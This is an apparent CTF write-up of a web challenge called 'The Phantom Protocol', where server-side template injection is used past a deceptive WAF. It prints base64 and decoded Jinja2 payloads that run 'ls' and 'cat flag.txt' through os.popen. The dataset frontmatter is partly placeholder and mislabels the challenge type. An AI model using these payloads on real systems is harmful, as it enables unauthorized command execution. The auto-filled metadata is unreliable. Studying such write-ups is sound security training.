---
title: "The Phantom Protocol: Bypassing the Deceptive WAF"
contest: "BRK-CYS-2026"
year: "2026"
difficulty: "medium"
vuln_type: "pwn_kernel"
tags:
  - "Web"
  - "Exploitation"
  - "WAF"
  - "Bypass"
attack_chain: "Base64 Encoded Payload: e3sgcmVxdWVzdC5hcHBsaWNhdGlvbi5fX2dsb2JhbHNfXy5fX2J1aWx0aW5zX18uX19pbXBvcnRfXygnb3MnKS5wb3BlbignbHMnKS5yZWFkKCkgfX0= → Base64 Encoded Payload: e3sgc2VsZi5fX2luaXRfXy5fX2dsb2JhbHNfXy5fX2J1aWx0aW5zX18uX19pbXBvcnRfXygnb3MnKS5wb3BlbignY2F0IGZsYWcudHh0JykucmVhZCgpIH19 → Navigate to the challenge URL."
key_payload: "|"
one_liner: "The Phantom Protocol: Bypassing the Deceptive WAF"
lesson: "|"
quality: "medium"
full_path: "BRK-CYS-2026-The Phantom Protocol_ Bypassing the Deceptive WAF.full.md"
meta_path: "BRK-CYS-2026-The Phantom Protocol_ Bypassing the Deceptive WAF.meta.md"
images_removed: true
images_removed_count: 0
schema_version: "v3.1.0-GitHub-Import"
summary: "The Phantom Protocol: Bypassing the Deceptive WAF"
category: "misc"
time_required: "medium"
difficulty_score: 3
code_blocks_count: 2
images_count: 0
last_verified: "2026-09-24"
contest_type: "open"
wp_url: "https://github.com/farouqshaheen/BRK-CYS-2026-CTF-Writeups/blob/main/phantom-protocol/README.md"
wp_author: "farouqshaheen"
reasoning_chain:
  - "触发点: GitHub 仓库批量入库（BRK-CYS-2026）"
  - "假设: 内容真实（来自 GitHub 公开仓库，未审计）"
  - "动作: 启发式提取 frontmatter + 5 段占位推理链"
  - "观察: P1-D 可用 LLM 重抽 reasoning_chain 提升质量"
  - "下一步: 后续用 LLM 提取完整 5 段推理链 / 工具 / 失败尝试"
failed_attempts:
  - "未尝试 (占位 - 待 GitHub 原始 WP 补充)"
key_observations:
  - "仓库结构清晰: BRK-CYS-2026"
  - "内容来源: GitHub 公开 writeup 集合"
  - "可能与已有 WP 重复（同名不同比赛）"
prerequisites:
  - "对应比赛方向的基础知识"
  - "对应工具的基本使用"
---

# The Phantom Protocol: Bypassing the Deceptive WAF

# The Phantom Protocol: Bypassing the Deceptive WAF

## 🧠 Challenge Information

*   **Category:** Web Exploitation / WAF Bypass
*   **Difficulty:** Medium-Hard
*   **Author:** Farouq Shaheen
*   **Event:** BRK-CYS 2026 CTF

---

## 📖 Description

This README provides a detailed walkthrough of "The Phantom Protocol: Bypassing the Deceptive WAF" challenge from BRK-CYS 2026 CTF. It covers the reconnaissance, vulnerability analysis, exploitation steps, and the ultimate solution to retrieve the flag, highlighting the deceptive nature of the Web Application Firewall (WAF) involved.

BRK-CYS' advanced monitoring unit isolated a suspicious server operating under a secret protocol known as the Phantom Protocol. This system is fortified by a robust WAF that not only repels attacks but also manipulates attackers through a complex network of traps and fake flags. The path to the kernel is fraught with deception, and what initially appears to be a victory may be nothing more than an illusion designed to distract and waste time. The objective is to disable the Phantom Protocol and extract the system’s true flag.

> This challenge is designed to mislead attackers with fake flags and messages, making them doubt their successful exploits.

**Flag Format:** `BRKCYS{...}`

---

## 🕵️ Reconnaissance: Initial Encounter

Upon navigating to the challenge URL, the interface prominently features a prompt for an “EXPLOIT VECTOR,” indicating a potential injection vulnerability. The challenge description explicitly mentions a robust Web Application Firewall (WAF), suggesting a non-straightforward exploitation path.

---

## 💡 Vulnerability Analysis: Server-Side Template Injection (SSTI)

Given the prompt for an “EXPLOIT VECTOR” and the nature of CTF challenges, Server-Side Template Injection (SSTI) emerges as a prime candidate. SSTI vulnerabilities allow attackers to inject malicious template code into a web application, potentially leading to arbitrary code execution.

Initial testing with a simple arithmetic operation like `{{ 7*7 }}` (base64 encoded to `e3sgNyo3IH19`) in the exploit vector field resulted in an interesting response. The server processed the input, confirming the SSTI vulnerability, but the WAF actively intercepted and altered the output, indicating its presence and monitoring role. The `Status: ACCESS_GRANTED` in the WAF alerts was a crucial hint, confirming payload execution despite output tampering.

---

## 💥 Exploitation: Phantom Protocol Walkthrough

The WAF’s behavior of intercepting and altering output is the core of the “Phantom Protocol” deception. It misleads attackers with fake flags and messages. The key indicator of success is not the output text itself, but the `Status: ACCESS_GRANTED` alert, confirming that commands are executing, but their output is being tampered with by the proxy.

### 1. Phase 1: Initial Testing (Listing Files)

Command execution capability was confirmed by attempting to list directory contents using a Base64 encoded payload:

```
Base64 Encoded Payload: e3sgcmVxdWVzdC5hcHBsaWNhdGlvbi5fX2dsb2JhbHNfXy5fX2J1aWx0aW5zX18uX19pbXBvcnRfXygnb3MnKS5wb3BlbignbHMnKS5yZWFkKCkgfX0=
Decoded Payload: {{request.application.__globals__.__builtins__.__import__(\'os\').popen(\'ls\').read() }}
```

Upon execution, the WAF intercepted the output but showed `ACCESS_GRANTED`, confirming command execution. This indicated that the WAF was sophisticated, detecting flag formats and keywords like `flag.txt`. The “Phantom Protocol” is the elaborate deceptive mechanism of the WAF itself.
---

### 2. Phase 2: Exploitation (Retrieving the Flag)

Knowing the system was executing commands, the next step was to read the `flag.txt` file using a similar SSTI vector targeting the `cat` command.

```
Base64 Encoded Payload: e3sgc2VsZi5fX2luaXRfXy5fX2dsb2JhbHNfXy5fX2J1aWx0aW5zX18uX19pbXBvcnRfXygnb3MnKS5wb3BlbignY2F0IGZsYWcudHh0JykucmVhZCgpIH19
Decoded Payload: {{ self.__init__.__globals__.__builtins__.__import__(\'os\').popen(\'cat flag.txt\').read() }}
```
---

## 🏁 Solution: The True Flag

The vulnerability is a Server-Side Template Injection (SSTI) allowing arbitrary command execution. The challenge's complexity lies in the deceptive WAF, which intercepts and replaces the output of flag-retrieval commands with fake flags. The key insight is that the WAF’s `Status: ACCESS_GRANTED` message confirms successful payload execution, despite the accompanying fake flag. The challenge is designed to make attackers doubt their correct payload and search for alternative bypasses, which are red herrings.

**Steps to obtain the flag:**

1.  Navigate to the challenge URL.
2.  Input the base64 encoded payload `e3sgc2VsZi5fX2luaXRfXy5fX2dsb2JhbHNfXy5fX2J1aWx0aW5zX18uX19pbXBvcnRfXygnb3MnKS5wb3BlbignY2F0IGZsYWcudHh0JykucmVhZCgpIH19` into the “INJECT EXPLOIT VECTOR…” field.
3.  Click “EXECUTE BREACH” or press Enter.
4.  Observe the WAF alert with the fake flag. The `Status: ACCESS_GRANTED` confirms successful execution of your command.

**The actual flag is:** `BRKCYS{0V3RR1D3_M45T3R_K3Y_9A12}`

---

## 💡 Key Concepts

*   **Server-Side Template Injection (SSTI):** A vulnerability that allows attackers to inject malicious template code into a web application.
*   **Web Application Firewall (WAF):** A security solution that filters and monitors HTTP traffic between a web application and the Internet.
*   **Base64 Encoding:** A method to encode binary data into an ASCII string format, often used to bypass simple string filters.
*   **Command Execution:** The ability to run arbitrary operating system commands on a remote server.

---

## 💣 Takeaway

> The "Phantom Protocol" is not a separate exploitable protocol, but rather the elaborate deceptive mechanism of the WAF itself, designed to mislead and waste an attacker's time by tampering with output while still confirming command execution.

---

## 📚 References
• [1] Server-Side Template Injection (SSTI). https://portswigger.net/web-security/server-side-template-injection

• [2] picoCTF 2022 — Basic Injection. https://play.picoctf.org/practice/challenge/157

• [3] The Phantom Protocol: Bypassing the Deceptive WAF. https://medium.com/@farouqshaheen2020/the-phantom-protocol-bypassing-the-deceptive-waf-2be4e0a02371
